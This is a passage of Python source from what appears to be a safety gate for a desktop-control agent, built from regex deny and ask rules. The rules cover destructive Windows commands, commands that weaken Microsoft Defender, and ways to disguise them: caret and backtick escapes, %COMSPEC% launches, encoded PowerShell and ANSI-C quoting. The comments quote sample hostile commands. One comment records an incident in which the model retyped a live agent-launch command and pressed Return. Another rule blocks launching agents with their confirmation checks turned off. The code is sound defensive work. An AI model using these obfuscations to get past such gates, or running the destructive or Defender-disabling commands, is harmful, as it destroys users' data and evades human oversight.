    re.I | re.X,
)


def windows_deny_v1(text: str) -> bool:
    """windows_deny with WINDOWS_DENY_TEXT_V1."""
    if WINDOWS_DENY_TEXT_V1.search(text):
        return True
    return "^" in text and bool(WINDOWS_DENY_TEXT_V1.search(_CARET.sub("", _CMD_QUOTE_CARET.sub(r"\1", text))))


# Changes that lower Microsoft Defender's protection without turning it off
# ask on a Windows client: any other Set-MpPreference or Add-MpPreference
# (-MAPSReporting 0, -PUAProtection 0, -EnableControlledFolderAccess
# Disabled, -SubmitSamplesConsent NeverSend, the ...ThreatDefaultAction Allow
# switches, -AttackSurfaceReductionOnlyExclusions,
# -ControlledFolderAccessAllowedApplications), its registry policy keys
# through reg add, Set-ItemProperty or New-ItemProperty, its WMI or CIM class
# MSFT_MpPreference, and stopping or reconfiguring its service WinDefend.
WINDOWS_ASK_TEXT = re.compile(
    r"\b(?:set|add)-mppreference\b"
    r"|\breg(?:\.exe)?\s++add\b[^;&|\r\n]*windows\s*+defender"
    r"|\b(?:set|new)-itemproperty\b[^;&|\r\n]*windows\s*+defender"
    r"|\bmsft_mppreference\b"
    r"|\bsc(?:\.exe)?\s++(?:stop|config|delete)\s++windefend\b"
    r"|\b(?:stop|set|suspend)-service\b[^;&|\r\n]*\bwindefend\b"
    r"|\bnet(?:\.exe)?\s++stop\s++windefend\b",
    re.I,
)
DEFENDER_REASON = "changes Microsoft Defender's protection"


def _windows_search(rx: re.Pattern, text: str) -> bool:
    """rx on the raw text and again without cmd.exe's ^ escapes; then the
    same without invisible marks (_INVISIBLE_MARKS), which can sit inside a
    word: "c\u00adall start diskpart" reads as call start diskpart."""
    for t in (text, _MARKS.sub("", text)) if _MARKS.search(text) else (text,):
        if rx.search(t) or ("^" in t and rx.search(_CARET.sub("", _CMD_QUOTE_CARET.sub(r"\1", t)))):
            return True
    return False


# main's pattern without its Defender arm (WINDOWS_DENY_TEXT now has the
# Defender rules): Start-Process, saps and start anywhere, as main read
# them. windows_deny denies on it unless prose_start(text), so the gate is
# laxer than main only on start inside a sentence and on Defender changes
# that ask.
_DEFENDER_ARM_V1 = "\n          | (?:set|add)-mppreference\\b[^;&|\\r\\n]*?\\s[-–—―](?:d\\w*+|exclusion\\w*+)"
if WINDOWS_DENY_TEXT_V1.pattern.count(_DEFENDER_ARM_V1) != 1:
    raise RuntimeError("WINDOWS_DENY_TEXT_V1 lost its Defender arm")
WINDOWS_DENY_TEXT_ANYWHERE = re.compile(WINDOWS_DENY_TEXT_V1.pattern.replace(_DEFENDER_ARM_V1, ""), re.I | re.X)
# Characters prose may hold besides letters, digits and whitespace.
_PROSE_CHARS = frozenset(".,!?'-:\\/")
# Words after which start is a command, not prose: start itself, saps,
# Start-Process, PowerShell's return, throw and exit, cmd's call, do, else
# and if, and Git Bash's then, elif, time, exec, nohup, env, command and
# winpty.
_NOT_PROSE_BEFORE_START = frozenset(
    (
        "start",
        "saps",
        "start-process",
        "return",
        "throw",
        "exit",
        "call",
        "do",
        "else",
        "if",
        "then",
        "elif",
        "time",
        "exec",
        "nohup",
        "env",
        "command",
        "winpty",
    )
)


def _prose_word_before_start(word: str) -> bool:
    """The word before a start in prose: it holds a letter and, without
    trailing punctuation, is not one of _NOT_PROSE_BEFORE_START ("," "!"
    "." or a /x switch hold no letter)."""
    has_letter = any(ch.isalnum() and ch != "_" and not ch.isdecimal() for ch in word)
    return has_letter and word.rstrip(".,!?:'") not in _NOT_PROSE_BEFORE_START


def prose_start(text: str) -> bool:
    """start inside a sentence ("Please start rm work on the branch"), where
    main's start-anywhere rule denied: only letters and digits (any script),
    whitespace and . , ! ? ' - : \\ / once invisible marks are dropped and
    the long s and Kelvin sign read as s and k, no word `if`, and every start
    word on its own: after whitespace (not glued to a , ; = or other mark, as
    in ",start", which cmd runs) and after a word that holds a letter and is
    not a command keyword (`start start del`, `return start shutdown`,
    `then start x`, `, start x` and `. start x` stay commands)."""
    t = _MARKS.sub("", text).replace("\u017f", "s").replace("\u212a", "k")
    if not all(ch.isspace() or ch in _PROSE_CHARS or (ch.isalnum() and ch != "_") for ch in t):
        return False
    low = t.lower()
    if "if" in re.findall(r"[^\W_]+", low):
        return False
    words = low.split()
    found = False
    for k, word in enumerate(words):
        i = word.find("start")
        while i >= 0:
            end = i + 5
            if (i == 0 or not word[i - 1].isalnum()) and (end == len(word) or not word[end].isalnum()):
                found = True
                if i > 0 or k == 0 or not _prose_word_before_start(words[k - 1]):
                    return False
            i = word.find("start", end)
    return found


def windows_asks(text: str) -> bool:
    """WINDOWS_ASK_TEXT, read as windows_deny reads text."""
    return _windows_search(WINDOWS_ASK_TEXT, text)


# Two more Windows checks next to WINDOWS_DENY_TEXT; they only add denies.
# WINDOWS_DENY_COMMAND reads command positions the way cmd splits words
# (, ; = and switches attached to the shell), the value of `set NAME=` and a
# command after `call`; WINDOWS_DENY_LAUNCH reads shell launches from any
# powershell, pwsh, cmd or %COMSPEC% word. Both run on the raw text and on
# normalize_windows_for_deny's texts (windows_deny_texts).
# What runs: an optional drive and folder, then the command.
_WIN_COMMAND = r"""
        @?(?:(?:[a-z]:)?[\\/\w.-]*[\\/])?
        (?:
            (?:del|erase|rd|rmdir|deltree|diskpart|shutdown|taskkill|bcdedit|cipher\s+/w|
               remove-item|ri|rm|clear-disk|initialize-disk|format-volume|remove-partition|
               remove-volume|stop-computer|restart-computer|stop-process|invoke-expression|iex)
               (?:\.exe)?(?=[\s/;&"']|,(?=[a-z]:|[\\/.%"'])|$)
          | (?:invoke-expression|iex)\(
          | format(?:\.com|\.exe)?\s+(?:[a-z]:|/)
          | sc(?:\.exe)?\s+delete\b
          | reg(?:\.exe)?\s+(?:delete|import|restore)\b
          | vssadmin(?:\.exe)?\s+delete\b
          | (?:powershell|pwsh)(?:\.exe)?\s+(?:-\w+\s+)*-e(?:nc(?:odedcommand)?)?\s
        )"""
# The switches before the command read one way and are matched possessively:
# a switch never starts where the command could. A run of them also stops at
# a switch that is itself a shell word (/cmd, -pwsh): that word starts its own
# match with the same switches, so nothing is lost, and each switch is read
# once instead of once per earlier shell word. Without both, "/cmd " repeated
# to the type cap took about 60 ms.
# cmd also splits words at , ; and =, and reads a switch right after its
# name (`cmd/c del x`, `cmd,/c del x`).
# Besides those, a command position is the value of `set NAME=`: cmd runs it
# back with %NAME% (`set x=del&& call %x% C:\foo`). cmd's `call` may come
# before the command.
# Possessive: a run of whitespace, commas, semicolons or equals signs is read
# once. What follows (a switch, the command, or more whitespace that \s*+
# reads anyway) never starts with one of those characters, so giving one
# back never finds a match, and backtracking through a long run of U+2028
# after `powershell` took 44 ms at the type cap.
_WIN_GAP = r"""(?:[\s,;=]++|(?=/\w+\s))"""
WINDOWS_DENY_COMMAND = re.compile(
    r"""(?:^|[;&|({'\r\n"]|\b(?:cmd|powershell|pwsh)(?:\.exe)?"""
    + _WIN_GAP
    + r"""(?:(?![/-](?:cmd|powershell|pwsh)\b|"""
    + _WIN_COMMAND
    + r""")[/-]\w+\s+)*+"""
    r"""|\bset\s+(?:/[ap]\s+)?["']?[\w.#$@-]+=)\s*+(?:call\s+)?""" + _WIN_COMMAND,
    re.I | re.X,
)
# Shell launches WINDOWS_DENY_COMMAND does not see, in a second pattern so its
# deny set is untouched and the two together only add denies:
# - cmd started through %COMSPEC%, $env:ComSpec or ${env:ComSpec}, optionally
#   quoted (`%COMSPEC% /c del x`, `& $env:ComSpec /c rd /s /q x`), and cmd
#   switches with a value (`cmd /e:on /c del x`);
# - switches that take a value before the command (`powershell -w hidden
#   -ExecutionPolicy Bypass -Command Remove-Item x`, `-w:hidden`, `-w "hidden"`);
# - -EncodedCommand by any prefix PowerShell accepts (-e, -en, -enc, ...) or
#   its alias -ec, after any switches (`powershell -w hidden -enc ...`), from
#   any powershell or pwsh word: bare, at the end of a path (quoted, or under
#   %SystemRoot% or $PSHOME), and after start, call, if, for ... do or any
#   other command, not only at a command position.
# Switches start with -, / or a dash PowerShell also accepts (en dash, em
# dash, horizontal bar). Only switches that take a value (PowerShell's, and
# Start-Process -ArgumentList) take one; a value never starts a new switch or
# a command (`-ea del x` is -ea, then del). The switches read one way and are
# matched possessively, so they never backtrack. A run of them stops at a
# switch that is a shell word of its own kind (-pwsh, /cmd), which starts its
# own match with the same switches. Slowest input found at the
# 2,000-character type cap: see test_windows_launch_check_stays_fast_at_the_type_cap.
_WIN_DASH = "[-/–—―]"
_WIN_ENCODED = r"(?:ec|e(?:n(?:c(?:o(?:d(?:e(?:d(?:c(?:o(?:m(?:m(?:a(?:n(?:d)?)?)?)?)?)?)?)?)?)?)?)?)?)"
# PowerShell switches that take a value, by name, prefix or alias.
_WIN_VALUED = (
    r"(?:w\w*|ex\w*|ep|arg\w*|ve?|ver\w*|in(?:p\w*)?|if|o(?:ut\w*)?|of|conf\w*|psc\w*|"
    r"settings\w*|custom\w*|ea|cp)"
)


# The shell words each launch starts at.
_WIN_PS_WORD = r"""\b(?:powershell|pwsh)(?:\.exe)?["']?"""
_WIN_CMD_WORD = r"""(?:\bcmd(?:\.exe)?|%comspec%|\$\{?env:comspec\}?)["']?"""


def _win_last(shell: str) -> str:
    # A value that ends in this shell word ends the switch run.
    return rf"(?![^\s;&|]*?{shell}\s)"


def _win_valued(value: str, shell: str) -> str:
    r"""A value-taking switch and its value. Spaces and colons separate them,
    and the separator is read once, possessively: `pwsh -w` and 2,000 colons
    took about 70 ms when [\s:]+ and the value both matched a colon. The
    three readings a backtracking separator allowed are spelled out:
    - the value after the separator (`-w hidden`, `-w:hidden`, `-w : hidden`);
    - a separator ending in a colon gives it to a value run (`-w ::x`);
    - a colon that ends the separator's last colon run is the value, and
      what follows is the next switch or the command (`-Verb : -enc ...`).
    A value that ends in a shell word of this launch's kind (`-w "pwsh`)
    ends the run: that word starts its own match with the same switches."""
    return rf"""{_WIN_VALUED}
        (?:[\s:]++(?!{_WIN_DASH}|{_WIN_COMMAND}){_win_last(shell)}(?=\S){value}
          |[\s:]++(?<=[\s:]:){_win_last(shell)}[^\s;&|]*+
          |(?>[\s:]+:)(?=\s))"""


def _win_switches(value: str, shell: str, encoded: bool) -> str:
    # Possessive: once read, the switches are never read another way. A run
    # stops at a switch that is, or whose value ends in, a shell word of this
    # launch's kind (-pwsh, /cmd, -w:pwsh): that word starts its own match
    # with the same switches.
    other = rf"(?!{_WIN_ENCODED}(?:[\s:]|$))\w+" if encoded else r"\w+"
    return rf"""
    (?:(?!{_WIN_DASH}{shell}\s){_WIN_DASH}
        (?:{_win_valued(value, shell)}
         |{other}(?::{_win_last(shell)}[^\s;&|]*+)?)
    \s+)*+"""


_WIN_PLAIN_VALUE = r"[^\s;&|]++"
# A PowerShell value may also be quoted, spaces inside (`-w "hidden"`,
# `-ExecutionPolicy 'Bypass'`). The switches are read both ways, so a quote
# that is not a value (`-Version '/c rd x'`) still denies. A quoted value
# naming PowerShell is not read: that word starts its own match. Nor is one
# that opens with a switch: -ArgumentList '-enc ...' passes it on.
_WIN_QUOTED_VALUE = (
    r"""(?:"(?:(?!\b(?:powershell|pwsh)\b)[^"\r\n])*+"|'(?:(?!\b(?:powershell|pwsh)\b)[^'\r\n])*+')"""
    rf"(?:{_WIN_PLAIN_VALUE})?"
)
_WIN_PS_VALUE = rf"""(?!["']{_WIN_DASH})(?:{_WIN_QUOTED_VALUE}|{_WIN_PLAIN_VALUE})"""
# The encoded switch may open a quoted argument line
# (`Start-Process powershell -ArgumentList '-enc ...'`).
_WIN_PS_TAIL = rf"""(?:["']?{_WIN_DASH}{_WIN_ENCODED}[\s:]|\s*+{_WIN_COMMAND})"""
WINDOWS_DENY_LAUNCH = re.compile(
    # cmd and its switches (/c, /d, /s, /e, /e:on, /v:off, /t:0a), and
    # Start-Process's (-Verb RunAs, -ArgumentList '/c del x'), then the
    # command. A cmd value is never quoted: the quote of -ArgumentList
    # '/c del x' opens the command line.
    rf"""{_WIN_CMD_WORD}{_WIN_GAP}{_win_switches(_WIN_PLAIN_VALUE, _WIN_CMD_WORD, False)}\s*+{_WIN_COMMAND}
        |{_WIN_PS_WORD}\s++{_win_switches(_WIN_PLAIN_VALUE, _WIN_PS_WORD, True)}{_WIN_PS_TAIL}
        |{_WIN_PS_WORD}\s++{_win_switches(_WIN_PS_VALUE, _WIN_PS_WORD, True)}
            {_WIN_PS_TAIL}""",
    re.I | re.X,
)
# Cheap literal checks before the two patterns above, on each reading. A
# match of either pattern ends in a command word other than powershell or
# pwsh, or in an encoded-command switch, which starts with a dash or slash
# and e (-e, -ec, -enc, /e, -EncodedCommand ...): _WIN_COMMAND's PowerShell
# arm needs -e, and WINDOWS_DENY_LAUNCH ends in _WIN_COMMAND or in that
# switch. A match of WINDOWS_DENY_LAUNCH also holds a shell word. Without
# them the patterns are not run.
# Same flags as the patterns, so case folding (the long s, the Kelvin sign)
# reads the same. tests/test_gate_parity_fixture.py checks that every
# fixture text a pattern matches also passes its check.
WIN_COMMAND_WORD = re.compile(
    r"del|erase|rd|rmdir|deltree|diskpart|shutdown|taskkill|bcdedit|cipher|remove-item|ri|rm|clear-disk|"
    r"initialize-disk|format-volume|remove-partition|remove-volume|stop-computer|restart-computer|"
    r"stop-process|invoke-expression|iex|format|sc|reg|vssadmin|[-/–—―]e",
    re.I,
)
WIN_SHELL_WORD = re.compile(r"cmd|comspec|powershell|pwsh", re.I)
# A cmd variable, %name% or %name:~0,0%, and with delayed expansion !name!.
_WIN_VARS = (r"%[A-Za-z_][\w#$@.{}()-]*+(?::[^%\r\n]*+)?%", r"![A-Za-z_][\w#$@.{}()-]*+(?::[^!\r\n]*+)?!")
_WIN_SPLIT_VAR = re.compile("|".join(rf"(?<=[A-Za-z]){v}|{v}(?=[A-Za-z])" for v in _WIN_VARS))
# A command name built from strings and run by the call operator & or the
# dot: & ('Remove'+'-Item') runs Remove-Item.
_PS_STRING = r"""(?:'([\w./-]*+)'|"([\w./-]*+)")"""
_PS_BUILT_CALL = re.compile(rf"""[&.]\s*+\(\s*+({_PS_STRING}(?:\s*+\+\s*+{_PS_STRING})++)\s*+\)""")


def _ps_built_name(match: re.Match[str]) -> str:
    return "& " + "".join(a or b for a, b in re.findall(_PS_STRING, match.group(1)))


def normalize_windows_for_deny(text: str, expand: bool = False) -> str:
    """Undo cmd caret (^) and PowerShell backtick (`) escapes and quote
    splitting for the Windows deny check only; backslashes stay, as they are
    path separators. The gate checks the raw text too, so this only adds denies.
    With expand, also read a command name built from strings and run with
    & or . (`& ('Remove'+'-Item')`) and drop cmd variables inside a word: windows_deny_texts checks that as a third text,
    as it can also remove what made a deny (a %COMSPEC% touching a word)."""
    # cmd joins the next line on after a caret at the end of a line (d^ then
    # el on the next line runs del); a PowerShell backtick there continues
    # the command like a space.
    out = re.sub(r"\^\r?\n", "", text)
    out = re.sub(r"`\r?\n", " ", out)
    if expand:
        out = _PS_BUILT_CALL.sub(_ps_built_name, out)
    # Quotes inside or around a bare word vanish: d"e"l, d""el and 'del' run del.
    out = re.sub(r"""(['"])([\w./-]*)\1""", r"\2", out)
    # cmd drops a caret and PowerShell a backtick before a letter: d^el, Re`move-Item.
    # A caret right after a quote or a slash is a regular expression's anchor
    # (grep "^del", s/^del //) and stays, as in windows_deny, except after
    # cmd /c ", whose quotes cmd strips (cmd /c "^del x").
    out = _CMD_QUOTE_CARET.sub(r"\1", out)
    out = re.sub(r"(?<![\"'/])\^(?=[A-Za-z0-9_.-])|`(?=[A-Za-z0-9_.-])", "", out)
    # A variable inside a word splits it: cmd expands d%x%el (x empty, or a
    # :~0,0 substring) and, with delayed expansion, d!x!el to del. Only a
    # variable touching a letter goes, so %COMSPEC% /c stays for the launch check.
    return _WIN_SPLIT_VAR.sub("", out) if expand else out


def windows_deny_texts(text: str) -> tuple[str, ...]:
    """The texts the Windows deny patterns read: raw, normalized, and
    normalized with strings joined and variables dropped, each once (a text
    equal to an earlier one gives the same answer, so it is not read again:
    at the type cap that halves the time on text with nothing to undo)."""
    normalized = normalize_windows_for_deny(text)
    expanded = normalize_windows_for_deny(text, expand=True)
    return tuple(dict.fromkeys((text, normalized, expanded)))


# cmd.exe drops a ^ before a character: `cmd /c ^del`, `d^el` run del. A ^
# right after a quote or a slash is a regular expression's start anchor
# (grep "^del", findstr "^rm ", Select-String '^rd ', s/^del //), not an
# escape, and stays. After a bracket it is cmd's (`(^del x)` runs del).
_CARET = re.compile(r"(?<![\"'/])\^")
# cmd /c "^del x": cmd strips the quotes around the /c or /k command, then
# reads the ^ as an escape.
_CMD_QUOTE_CARET = re.compile(r"(/[cCkK]\s*+\")\^")


def _windows_caret_reading(text: str) -> str:
    """Public #607's reading: caret and backtick line ends become a space,
    quotes around a bare word go, every cmd ^ goes (as _CARET drops it) and
    a PowerShell backtick before a letter goes. It drops a ^ that
    normalize_windows_for_deny keeps (`rd^ x`, ^`del), so WINDOWS_DENY_TEXT
    reads it as one more text; the other readings stay, so it only adds denies."""
    out = re.sub(r"[\^`]\r?\n", " ", text)
    out = re.sub(r"""(['"])([\w./-]*)\1""", r"\2", out)
    out = _CARET.sub("", _CMD_QUOTE_CARET.sub(r"\1", out))
    return re.sub(r"`(?=[A-Za-z0-9_.-])", "", out)


def windows_deny(text: str) -> bool:
    """WINDOWS_DENY_TEXT on the raw text, and again without cmd.exe's ^
    escapes, as the Unix check drops a backslash before a letter, and the
    same without invisible marks (_windows_search); or main's start-anywhere
    reading (WINDOWS_DENY_TEXT_ANYWHERE) unless start sits in prose. Then
    WINDOWS_DENY_TEXT on _windows_caret_reading, and WINDOWS_DENY_COMMAND and
    WINDOWS_DENY_LAUNCH on windows_deny_texts: these only add denies."""
    if _windows_search(WINDOWS_DENY_TEXT, text) or (
        _windows_search(WINDOWS_DENY_TEXT_ANYWHERE, text) and not prose_start(text)
    ):
        return True
    # A caret reading equal to the text, or to the text without ^ escapes,
    # was read above (_windows_search); it is not read again.
    if any(ch in text for ch in "^`'\""):
        caret = _windows_caret_reading(text)
        read = (text, _CARET.sub("", _CMD_QUOTE_CARET.sub(r"\1", text)))
        if caret not in read and WINDOWS_DENY_TEXT.search(caret):
            return True
    return any(
        WIN_COMMAND_WORD.search(t)
        and (WINDOWS_DENY_COMMAND.search(t) or (WIN_SHELL_WORD.search(t) and WINDOWS_DENY_LAUNCH.search(t)))
        for t in windows_deny_texts(text)
    )


# Characters that type as Return: line feed and carriage return, Enter
# (U+0003), the other line breaks Python splits lines on (vertical tab, form
# feed, file/group/record separators, next line) and the Unicode line and
# paragraph separators.
LINE_BREAKS = frozenset("\n\r\x03\x0b\x0c\x1c\x1d\x1e\x85\u2028\u2029")
# The same set inside a regex character class.
_BREAKS = "".join(re.escape(ch) for ch in sorted(LINE_BREAKS))

# Typing a command that starts another Freefall agent (public #63: under
# --live the model retyped a `freefall run --live --yes-live ...` it saw on
# screen into a terminal and pressed Return, at risk 0). Such a command asks;
# one that also turns the new agent's checks off is refused. Versions before
# the CLI took whole flag names only read `--yes` as --yes-live and `--no-c`
# as --no-confirm, so prefixes still count. A command typed in pieces is
# checked again on Return (typed_line); history recall and aliases are not
# seen here, and the acting lock (safety/acting.py) stops a second live run.
_AGENT_PATH = rf"""(?:['"][^'"{_BREAKS}]*[\\/]|(?:[\w.~:%$-]*+[\\/])*+)"""
_FREEFALL_AGENT = re.compile(
    rf"""(?:\A|(?<=[\s;&|(`'"{_BREAKS}]))
        (?:(?:uvx|pipx\s+run|uv\s+(?:tool\s+)?run)\s+)?
        {_AGENT_PATH}
        (?:
            (?:pythonw?[\d.]*|pyw?)(?:\.exe)?['"]?(?:\s+-(?!m\s+(?:freefall|freefall)(?:\.cli)?\s)[\w.-]++)*+
            \s+-m\s+(?:freefall|freefall)(?:\.cli)?
            \s+(?:run|serve|connect|mcp)\b
          | (?:freefall|freefall)
            (?:
                (?:-client)?(?:\.(?:exe|cmd|bat))?['"]?\s+(?:run|serve|connect|mcp)\b
              | -brain(?:\.(?:exe|cmd|bat))?['"]?(?=\s|[;&|`)]|\Z)
              | -(?:windows(?:\.exe)?|linux)['"]?
                (?=\s+(?:--fake\s+)?--(?:text|mode|private|brain|yes|confirm(?:ations)?|seconds)\b|\s+connect\b)
            )
        )""",
    re.I | re.X,
)
# main's pattern before public #2355, read the way main read it
# (finditer): never laxer than main. The pattern above shares one greedy
# quoted path with the python form and restarts one character on, so a
# quoted path with a space ("C:\Program Files\...") could reach a later name
# and lose the refusal main gave; a refusal from either reading stands.
_FREEFALL_AGENT_V1 = re.compile(
    rf"""(?:\A|(?<=[\s;&|(`'"{_BREAKS}]))
        (?:
            (?:[\w.~:%$-]*[\\/])*(?:python[\d.]*|py)(?:\.exe)?['"]?(?:\s+-[\w.]+)*
            \s+-m\s+(?:freefall|freefall)(?:\.cli)?
          | (?:(?:uvx|pipx\s+run|uv\s+(?:tool\s+)?run)\s+)?
            (?:['"][^'"{_BREAKS}]*[\\/]|(?:[\w.~:%$-]*[\\/])*)(?:freefall|freefall)(?:-client)?(?:\.exe)?['"]?
        )
        \s+(?:run|serve|connect|mcp)\b""",
    re.I | re.X,
)
_COMMAND_LEAD = frozenset(" \t'\"(`")  # skipped back over before a command start (with any \s)
_COMMAND_END = re.compile(rf"[;&|`){_BREAKS}]")
# Separators inside quotes (a task text "open Notes (or Pages); then") do not
# end the command; a line break does.
_QUOTED = re.compile(rf"""'[^'{_BREAKS}]*'|"[^"{_BREAKS}]*\"""")
# --yes-live, --no-confirm and their prefixes; connect's --confirmations off
# and --confirm yes (a headless client then says yes to every confirmation).
_CHECKS_OFF = re.compile(
    r"""(?<!\S)(?:--y[\w-]*|--no-c[\w-]*|--confirmations(?:\s+|=)['"]?off\b|--confirm(?:\s+|=)['"]?yes\b)""",
    re.I,
)


def at_command_position(text: str, start: int) -> bool:
    """Whether a shell starts a new command at text[start]: the start of the
    text or of a line (any of LINE_BREAKS: each types as Return), or after
    ; & | $(, also opening a subshell or backtick substitution there.
    Mid-sentence Markdown code and prose are not. Linear: one step back per
    skipped character (a regex search here grew with the square of the input)."""
    j = start
    while j > 0 and (text[j - 1] in _COMMAND_LEAD or text[j - 1].isspace()):
        j -= 1
    if j == 0 or text[j - 1] in ";&|" or text[j - 1] in LINE_BREAKS:
        return True
    if text[j - 1] == "$" and text[j : j + 1] == "(":
        return True
    return any(ch in LINE_BREAKS for ch in text[j:start])


# A backslash before any character that types as Return continues the command
# on the next line, so the command is read as one line.
_CONTINUATION = re.compile(rf"\\[{_BREAKS}]")


def starts_freefall_agent(text: str) -> str | None:
    """'deny' when the text runs a Freefall agent with its checks off,
    'confirm' when it runs one at all, else None."""
    found = None
    for t in dict.fromkeys(_CONTINUATION.sub("", v) for v in (text, normalize_for_deny(text))):
        masked = _QUOTED.sub(lambda q: re.sub(r"[;&|`)]", " ", q.group()), t)
        for m in _agent_matches(t):
            if at_command_position(t, m.start()):
                end = _COMMAND_END.search(masked, m.end())
                args = t[m.end() : end.start() if end else len(t)]
                if _CHECKS_OFF.search(args):
                    return "deny"
            found = "confirm"
    return found


def _agent_matches(t: str):
    """_FREEFALL_AGENT from every start (a match that is not a command start
    must not hide a later one), then main's _FREEFALL_AGENT_V1 as main read it."""
    pos = 0
    while m := _FREEFALL_AGENT.search(t, pos):
        pos = m.start() + 1
        yield m
    yield from _FREEFALL_AGENT_V1.finditer(t)


# Windows: Shift+Delete deletes files without the Recycle Bin. Closing asks
# too (CLOSE_COMBOS below), and so do Run and locking (WINDOWS_SYSTEM_COMBOS).
WINDOWS_CONFIRM_COMBOS = [{"shift", "forwarddelete"}]
# Windows only (the Win key is `cmd`): Win+R opens the Run box, which starts
# any command typed into it, and Win+L locks the PC, which ends the session the
# user is watching. Both ask, like a send.
WINDOWS_SYSTEM_COMBOS = [{"cmd", "r"}, {"cmd", "l"}]
SYSTEM_REASON = "opens Run or locks the PC"
# Quitting an app and closing a window or tab can lose unsaved work and
# whatever the window held, and the model cannot see what that is: these ask
# at any risk score, like deleting, and also with confirmations off (the
# switch is not meant to allow losing unsaved work). A chord that contains
# one asks too (cmd+shift+q logs out, cmd+option+w closes every window).
CLOSE_COMBOS = [{"cmd", "q"}, {"cmd", "w"}]
# The one exception to this rule (SafetyGate._closes_asked_tab): cmd+w alone,
# no other key down, in one of these browsers (macOS bundle ids, lowercase),
# when the task's own words ask to close a tab or window and nothing was typed
# during the task. A browser warns by itself before it closes a page with an
# unsaved form. cmd+q, every chord (cmd+shift+w, cmd+option+w), every other
# app, and Windows and Linux keep the ask.
CLOSE_TAB_BROWSERS = frozenset(
    {
        "com.apple.safari",
        "com.google.chrome",
        "com.microsoft.edgemac",
        "org.mozilla.firefox",
        "company.thebrowser.browser",
        "com.brave.browser",
    }
)
# The whole task is a request to close a tab or a window, and nothing else:
# "close this tab", "close the YouTube tab", "close the window", "ferme
# l'onglet", "schließe den aktuellen Tab", "cierra la pestaña", "chiudi la
# scheda", "fecha a aba", with "please" or "in Safari" at most. It starts with
# the verb, so "don't close this tab" or "find places close to me in a new tab"
# never match; a name before the noun only for a tab, so "close the cookie
# popup window" (a page's own pop-up, which cmd+w does not close) asks.
_CLOSE_VERB = r"(?:close|ferme[rz]?|schlie(?:ß|ss)e?n?|cierra|chiudi|fecha)"
_CLOSE_PLEASE = r"(?:please|bitte|por\s+favor|per\s+favore|s'il\s+(?:te|vous)\s+pla[iî]t)"
_CLOSE_DET = (
    r"(?:this|that|the|my|these|those|cet|cette|ce|les|le|la|l'|den|das|die|diesen|dieses|diese|"
    r"esta|este|esa|ese|estas|estos|questa|questo|quella|quello|queste|essa|esse|as|os|a|o)"
)
_CLOSE_ADJ = (
    r"(?:current|active|open|actuel(?:le)?|aktuelle[nrs]?|offene[nrs]?|actual|abierta|corrente|aperta|atual|aberta)"
)
_CLOSE_TAB = r"(?:tabs?|onglets?|pesta[nñ]as?|sched[ae]|abas?)"
_CLOSE_WINDOW = r"(?:windows?|fen[eê]tres?|fenster|ventanas?|finestr[ae]|janelas?)"
CLOSE_TAB_TASK = re.compile(
    rf"(?i)\s*(?:{_CLOSE_PLEASE}[,\s]+)?{_CLOSE_VERB}\s+(?:{_CLOSE_DET}\s*)?"
    rf"(?:(?:{_CLOSE_ADJ}\s+)?(?:[\w.'’-]+\s+){{0,3}}{_CLOSE_TAB}|(?:{_CLOSE_ADJ}\s+)?{_CLOSE_WINDOW})"
    rf"(?:\s+{_CLOSE_ADJ})?(?:\s+(?:in|en|im|dans|nel|na|no)\s+[\w.]+)?(?:[,\s]+{_CLOSE_PLEASE})?\s*[.!]?\s*"
)
# Windows and Linux: Alt+F4 closes the window or app, Ctrl+F4 and Ctrl+W close
# a tab or document, Ctrl+Q quits (Linux apps, Firefox, Chrome).
WINDOWS_CLOSE_COMBOS = [{"option", "f4"}, {"control", "f4"}, {"control", "w"}, {"control", "q"}]
CLOSE_REASON = "quits or closes"
# Lock, sleep, log out, restart, shut down and force quit (system_items.py):
# refused unless the user's own request names the action, then asked
# (SafetyGate.system_check).
SYSTEM_NAMES = "a lock, sleep, log out, restart, shut down or force quit"


# $'...' as bash reads it (ANSI-C quoting). One linear scan per string, no
# regular expression: a body is read to its closing quote whatever it holds.
_ANSI_C_KEEP = re.compile(r"[\w./-]")
_ANSI_C_SIMPLE = {
    "a": 7,
    "b": 8,
    "e": 27,
    "E": 27,
    "f": 12,
    "n": 10,
    "r": 13,
    "t": 9,
    "v": 11,
    "\\": 92,
    "'": 39,
    '"': 34,
    "?": 63,
}
_HEX = frozenset("0123456789abcdefABCDEF")
_OCTAL = frozenset("01234567")
_ANSI_C_DIGITS = {"x": 2, "u": 4, "U": 8}


def _digits(text: str, i: int, allowed: frozenset, most: int) -> int:
    j = i
    while j < len(text) and j - i < most and text[j] in allowed:
        j += 1
    return j


def _ansi_c_escape(body: str, i: int) -> tuple[int | str, int]:
    r"""The escape at body[i] (a backslash) in the body of a $'...' (the
    text between its quotes): its code point, or the text bash keeps as
    written, and where the escape ends. Bash takes up to 2 hex digits after
    \x, 4 after \u, 8 after \U and 3 octal digits (keeping the low 8 bits:
    \563 is "s", \400 is NUL); \cX is toupper(X) & 0x1F (\c@ is NUL), and
    \c\ also takes a second backslash right after it; \c at the end of the
    body and an unknown escape stay as written."""
    c = body[i + 1] if i + 1 < len(body) else ""
    if c in _ANSI_C_SIMPLE:
        return _ANSI_C_SIMPLE[c], i + 2
    if c in _ANSI_C_DIGITS:
        j = _digits(body, i + 2, _HEX, _ANSI_C_DIGITS[c])
        return (int(body[i + 2 : j], 16), j) if j > i + 2 else ("\\" + c, i + 2)
    if c in _OCTAL:
        j = _digits(body, i + 1, _OCTAL, 3)
        return int(body[i + 1 : j], 8) & 0xFF, j
    if c == "c" and i + 2 < len(body):
        x = body[i + 2]
        byte = ord(x.upper()) if x.isascii() else x.encode()[0]  # C toupper on the byte
        j = i + 3
        if x == "\\" and body[j : j + 1] == "\\":
            j += 1
        return byte & 0x1F, j
    if not c:
        return "\\", i + 1
    return "\\" + c, i + 2


def _ansi_c_char(code: int) -> str:
    """A decoded escape, kept only when it is a word character, ".", "/" or
    "-"; anything else (a line break, ";", "|") reads as "_": bash keeps the
    decoded character inside the word, so it never splits the line the deny
    check reads. Code 0 is NUL, which ends what bash keeps of the string;
    bash drops a \\U escape at 0x80000000 or above."""
    if code == 0:
        return "\0"
    if code >= 0x80000000:
        return ""
    if code > 0x10FFFF or 0xD800 <= code <= 0xDFFF:
        return "_"
    ch = chr(code)
    return ch if _ANSI_C_KEEP.fullmatch(ch) else "_"


def _ansi_c_body(body: str, cut: bool) -> str:
    """What bash puts in the word for the body of a $'...': escapes decoded
    and, with cut, nothing from a NUL on (su$'\\0 x'do ls runs sudo ls);
    without cut a NUL reads as "_"."""
    out: list[str] = []
    i = 0
    while i < len(body):
        if body[i] == "\\":
